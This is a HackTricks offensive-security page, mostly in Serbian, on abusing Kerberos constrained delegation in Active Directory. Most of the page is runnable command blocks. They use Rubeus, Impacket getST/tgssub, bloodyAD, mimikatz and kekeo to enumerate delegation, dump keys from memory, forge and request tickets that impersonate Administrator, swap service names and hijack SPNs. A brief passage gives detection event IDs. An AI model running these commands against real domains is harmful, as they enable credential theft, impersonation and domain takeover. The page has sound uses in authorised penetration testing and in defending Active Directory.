# <span class="translation-source-anchor" id="constrained-delegation"></span>Ограничена делегација

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="constrained-delegation-1"></span>Ограничена делегација

Користећи ово, администратор домена може **да дозволи** рачунару да се **представља као корисник или рачунар** у односу на било коју **услугу** на рачунару.

- **Услуга за корисника за себе (_S4U2self_):** Сваки **налог услуге који поседује SPN** обично може да прибави TGS за себе у име произвољног корисника. Ако налог има и [TrustedToAuthForDelegation](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) (T2A4D) у _userAccountControl_, тај TGS може да се **прослеђује**, што омогућава да транзиција протокола буде непосредно корисна за **класичну ограничену делегацију**.
- **Услуга за корисника преко посредника (_S4U2proxy_):** **Налог услуге** може да прибави TGS у име корисника за SPN-ове наведене у **msDS-AllowedToDelegateTo**. Улазна карта која се користи у S4U2Proxy мора да буде **проследива** карта ка услузи која врши делегирање: или стварна карта клијент-услуга прикупљена од жртве или карта генерисана помоћу **S4U2Self + T2A4D**.

**Напомена**: Ако је корисник у AD-у означен као „_Налог је осетљив и не може да се делегира_“ или је члан групе **Protected Users**, обично **нећете моћи да се представљате као** тај корисник путем ограничене делегације. У савременим доменима, при циљању налога са омогућеном делегацијом предност дајте **AES** материјалу уместо претпоставкама заснованим искључиво на RC4.

То значи да, ако **компромитујете хеш услуге** , можете да се **представљате као корисници** и прибавите **приступ** у њихово име било којој **услузи** на наведеним рачунарима (могуће **повишење привилегија**).

Штавише, **нећете имати приступ само услузи за коју корисник може да се представља, већ и било којој услузи** , јер се SPN (тражени назив услуге) не проверава (овај део карте није шифрован нити потписан). Зато, ако имате приступ **CIFS услузи** , можете имати приступ и **HOST услузи** , користећи, на пример, заставицу `/altservice` у алатки Rubeus. Исту слабост замене SPN-а злоупотребљавају и **Impacket getST -altservice** и други алати.

Такође, за експлоатацију **DCSync** потребан је **приступ LDAP услузи на DC-у**.

```bash:Enumerate
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

```bash:Linux / LDAP enumeration
# NetExec: enumerate constrained / unconstrained / RBCD in one shot
nxc ldap dc.corp.local -u user -p 'Password123!' --find-delegation

# bloodyAD / msldap: LDAP-first enumeration from Linux
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap constrained
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap s4u2proxy
```

**Напомена за оператере:** не ослањајте се само на снимке екрана из **ADUC-а** или BloodHound-а при провери налога **gMSA/sMSA** . На тим налозима често није приказана уобичајена картица Delegation, зато непосредно попишите сирове атрибуте **`userAccountControl`** и **`msDS-AllowedToDelegateTo`** .

```bash:Quick Way
# Generate TGT + TGS impersonating a user knowing the hash
Rubeus.exe s4u /user:sqlservice /domain:testlab.local /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:ldap /ptt
```

### <span class="translation-source-anchor" id="protocol-transition-vs-kerberos-only-constrained-delegation"></span>Транзиција протокола у односу на ограничену делегацију само преко Kerberos-а

Ако компромитовани налог има **T2A4D**, обично можете да изведете цео ланац **`S4U2Self -> S4U2Proxy`** користећи само кључ услуге/TGT.<sup>[[2]](#references)</sup>

Ако има само **`msDS-AllowedToDelegateTo`** (класични режим **„Користи само Kerberos“** ), делегација и даље може да се злоупотреби, али улазна карта за S4U2Proxy мора да буде **проследива карта од корисника ка услузи** која се односи на услугу која врши делегирање. Један начин је да се TGS жртве прикупи из **LSASS/ccache** и проследи у другу фазу (`/tgs:` у алатки Rubeus). **Непроследива** S4U2Self карта **није** довољна за класичну ограничену делегацију; ако вам је то једина улазна карта, уместо тога проверите [ограничену делегацију засновану на ресурсима](resource-based-constrained-delegation.md).<sup>[[2]](#references)</sup>

Други условни пут је да се најпре обави [RBCD](resource-based-constrained-delegation.md) скок до услуге која врши делегирање: ако се тако добије **проследива** карта за предвиђеног корисника и услугу, та карта се може тестирати као улазна карта за каснији S4U2Proxy скок који користи само Kerberos. Потврдите заставице прве карте, SPN услуге која врши делегирање, њену листу дозвољених циљева и сва ограничења делегирања корисника; сама контрола над RBCD атрибутом не доказује да је други скок могућ.

### <span class="translation-source-anchor" id="cross-domain-constrained-delegation-notes-2025"></span>Напомене о ограниченој делегацији између домена (од 2025. надаље)

Од **Windows Server 2012/2012 R2** , KDC подржава **ограничену делегацију између домена/шума** путем проширења S4U2Proxy. Савремене верзије (Windows Server 2016–2025) задржавају ово понашање и додају два PAC SID-а који означавају транзицију протокола:<sup>[[1]](#references)</sup>

- `S-1-18-1` (**AUTHENTICATION_AUTHORITY_ASSERTED_IDENTITY**) када је корисник аутентификован на уобичајен начин.
- `S-1-18-2` (**SERVICE_ASSERTED_IDENTITY**) када је услуга потврдила идентитет путем транзиције протокола.

Очекујте `SERVICE_ASSERTED_IDENTITY` унутар PAC-а када се транзиција протокола користи између домена, што потврђује да је корак S4U2Proxy успео.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="impacket--linux-tooling-altservice--full-s4u"></span>Impacket / алати за Linux (altservice и комплетан S4U)

Новије верзије Impacket-а (0.11.x+) пружају исти S4U ланац и замену SPN-а као и Rubeus:<sup>[[2]](#references)</sup>

```bash
# Get TGT for delegating service (hash/aes)
getTGT.py contoso.local/websvc$ -hashes :8c6264140d5ae7d03f7f2a53088a291d

# S4U2self + S4U2proxy in one go, impersonating Administrator to CIFS then swapping to HOST
getST.py -spn CIFS/dc.contoso.local -altservice HOST/dc.contoso.local \
         -impersonate Administrator contoso.local/websvc$ \
         -hashes :8c6264140d5ae7d03f7f2a53088a291d -k -dc-ip 10.10.10.5

# Inject resulting ccache
export KRB5CCNAME=Administrator.ccache
smbclient -k //dc.contoso.local/C$ -c 'dir'

# If you already have a ticket/ccache for the right host, rewrite only the service class offline
# (same SPN-swapping idea as Rubeus /altservice)
tgssub.py -in Administrator.ccache -out Administrator_HOST.ccache -altservice host/dc.contoso.local
export KRB5CCNAME=Administrator_HOST.ccache
```

Ако желите да прво фалсификујете кориснички ST (нпр. ако имате само хеш ван мреже), упарите **ticketer.py** са **getST.py** за S4U2Proxy. `tgssub.py` је такође користан ако већ имате исправан ccache и само треба да замените класу услуге за исти хост. Погледајте отворени проблем Impacket-а #1713 за актуелне особености (KRB_AP_ERR_MODIFIED када се фалсификовани ST не подудара са кључем SPN-а).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="spn-jacking-redirecting-a-constrained-delegation-target"></span>SPN-jacking: преусмеравање циља ограничене делегације

Класична ограничена делегација овлашћује **ниску SPN-а** у `msDS-AllowedToDelegateTo`, а не непроменљиви SID циља. Током S4U2Proxy-а, KDC разрешава налог који тренутно поседује тај SPN и шифрује сервисну карту дугорочним кључем тог налога. Зато контрола над налогом који делегира, заједно са дозволом `WriteSPN` над налогом друге услуге/рачунара, може да преусмери непромењено ограничење делегације без `SeEnableDelegationPrivilege`.<sup>[[5]](#references)[[6]](#references)</sup>

Постоје две варијанте:<sup>[[5]](#references)</sup>

- **Ghost SPN-jacking:** дозвољени SPN је осиротео јер је његов претходни власник избрисан, преименован или му је уклоњен SPN. Додајте га директно налогу жељеног циља.
- **Live SPN-jacking:** SPN и даље припада изворном налогу. Провера дуплираних SPN-ова обично спречава упис на одредишту, па је `WriteSPN` потребан над оба објекта: уклоните га са извора, додајте циљу, прибавите карту и вратите првобитну регистрацију.

Следећи апстраховани ток рада у Linux-у премешта дозвољени SPN, покреће S4U као компромитовани налог који делегира и преписује назив услуге у карти на корисну услугу на новом циљу.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
# Omit this deletion for a ghost SPN
bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap delspn "$SOURCE_DN" "$DELEGATED_SPN"

bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap addspn "$TARGET_DN" "$DELEGATED_SPN"

getST.py -dc-ip "$DC_IP" -spn "$DELEGATED_SPN" \
  -impersonate Administrator -altservice "cifs/$TARGET_FQDN" \
  "$DOMAIN/$DELEGATING_ACCOUNT:$DELEGATING_PASSWORD"
```

`-altservice` је други, одвојени примитив. Карта S4U2Proxy је шифрована за налог који сада поседује `$DELEGATED_SPN`; пошто се назив услуге карте (`sname`) налази изван шифрованог тела карте, алати могу да замене класу услуге/име хоста другом услугом која користи исти кључ налога. SPN-jacking прво мења **који кључ налога** штити карту, док замена класе услуге мења **где се та карта представља**.<sup>[[5]](#references)[[6]](#references)</sup>

Код live jacking-а, одмах након прибављања карте вратите два LDAP уписа да не бисте пореметили исправан рад легитимне услуге. На DC-овима са омогућеним надзором налога рачунара, потражите безбедносни догађај **4742** у ком се `servicePrincipalName` уклања са једног рачунара и убрзо додаје другом, нарочито када се име хоста SPN-а разликује од `dNSHostName` одредишта. Упоредите са догађајем **4769**: S4U2Self приказује исти налог као клијента и услугу, док S4U2Proxy попуњава поље **Transited Services**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="configuring-delegation-on-a-controlled-account"></span>Конфигурисање делегације на налогу под контролом

Овај пут захтева **ефективан приступ за упис** у атрибуте делегације налога рачунара или услуге (на пример, `GenericAll` или `WriteDACL` праћен изменом ACL-а) **и** корисничко право `SeEnableDelegationPrivilege` за налог који врши LDAP измену. Microsoft zahteva tu privilegiju prilikom izmene atributa `msDS-AllowedToDelegateTo`; sama prava nad objektom ne zaobilaze ovaj zahtev. Proverite oba preduslova pre nego što upotrebite LDAP klijent kao što je **bloodyAD** za podešavanje delegiranja sa prelaskom protokola delegiranja.<sup>[[Microsoft ADTS modify-operation security checks](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c714e48c-ea21-48b0-913d-fc065ab3dda3)]</sup>

```bash
# Set TRUSTED_TO_AUTH_FOR_DELEGATION and point delegation to CIFS/DC
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local add uac WEBSRV$ -f TRUSTED_TO_AUTH_FOR_DELEGATION
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local set object WEBSRV$ msDS-AllowedToDelegateTo -v 'cifs/dc.corp.local'
```

Postojeći račun računara može biti odgovarajući kandidat čak i kada je `ms-DS-MachineAccountQuota` nula; ova kvota ograničava podrazumevani način kreiranja novih računara, a ne prava nad postojećim objektom. Da biste koristili podešeno delegiranje, potrebno je i da imate pristup ključu ili lozinci računa koji delegira, važeće ime glavnog bezbednosnog principala (SPN) i ciljnog korisnika čije se akreditacije mogu delegirati. Ove uslove i efektivni pristup direktorijumu treba proveriti zasebno.

- Korak 1: **Preuzmite TGT dozvoljene usluge**

```bash:Get TGT
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

> [!WARNING]
> Postoje **i drugi načini da se pribavi TGT** , odnosno **RC4** ili **AES256** , bez SYSTEM privilegija na računaru, kao što su Printer Bug, nekontrolisano delegiranje, NTLM relay i zloupotreba usluge Active Directory Certificate Services.
>
> **Samo posedovanje tog TGT-a (ili heširanih podataka) omogućava vam da izvedete ovaj napad bez kompromitovanja celog računara.**

- Korak 2: **Preuzmite TGS za uslugu lažno se predstavljajući kao korisnik**

```bash:Using Rubeus
# Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

# Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

```bash:kekeo + Mimikatz
#Obtain a TGT for the constrained-delegation user
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d

#Get a TGS for the service you are allowed (in this case time) and for other one (in this case LDAP)
tgs::s4u /tgt:TGT_dcorpadminsrv$@DOLLARCORP.MONEYCORP.LOCAL_krbtgt~dollarcorp.moneycorp.local@DOLLAR CORP.MONEYCORP.LOCAL.kirbi /user:Administrator@dollarcorp.moneycorp.local /service:time/dcorp-dc.dollarcorp.moneycorp.LOCAL|ldap/dcorpdc.dollarcorp.moneycorp.LOCAL

#Load the TGS in memory
Invoke-Mimikatz -Command '"kerberos::ptt TGS_Administrator@dollarcorp.moneycorp.local@DOLLARCORP.MONEYCORP.LOCAL_ldap~ dcorp-dc.dollarcorp.moneycorp.LOCAL@DOLLARCORP.MONEYCORP.LOCAL_ALT.kirbi"'
```

[**Više informacija na ired.team.**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation) i [**https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61**](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Pregled ograničenog Kerberos delegiranja (Microsoft Learn, 2025)](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [2] [Zloupotreba delegiranja uz Impacket (2. deo): ograničeno delegiranje (Black Hills, 2025)](https://www.blackhillsinfosec.com/abusing-delegation-with-impacket-part-2/)
- [3] [Ograničeno Kerberos delegiranje (ired.team)](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation)
- [4] [Kerberosity je srušio domen: Pregled ofanzivnog Kerberosa (SpecterOps)](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [5] [Elad Shamir - SPN-jacking: granični slučaj zloupotrebe WriteSPN-a](https://www.semperis.com/blog/spn-jacking-an-edge-case-in-writespn-abuse/)
- [6] [0xdf - HTB Pirat](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)

{{#include ../../banners/hacktricks-training.md}}
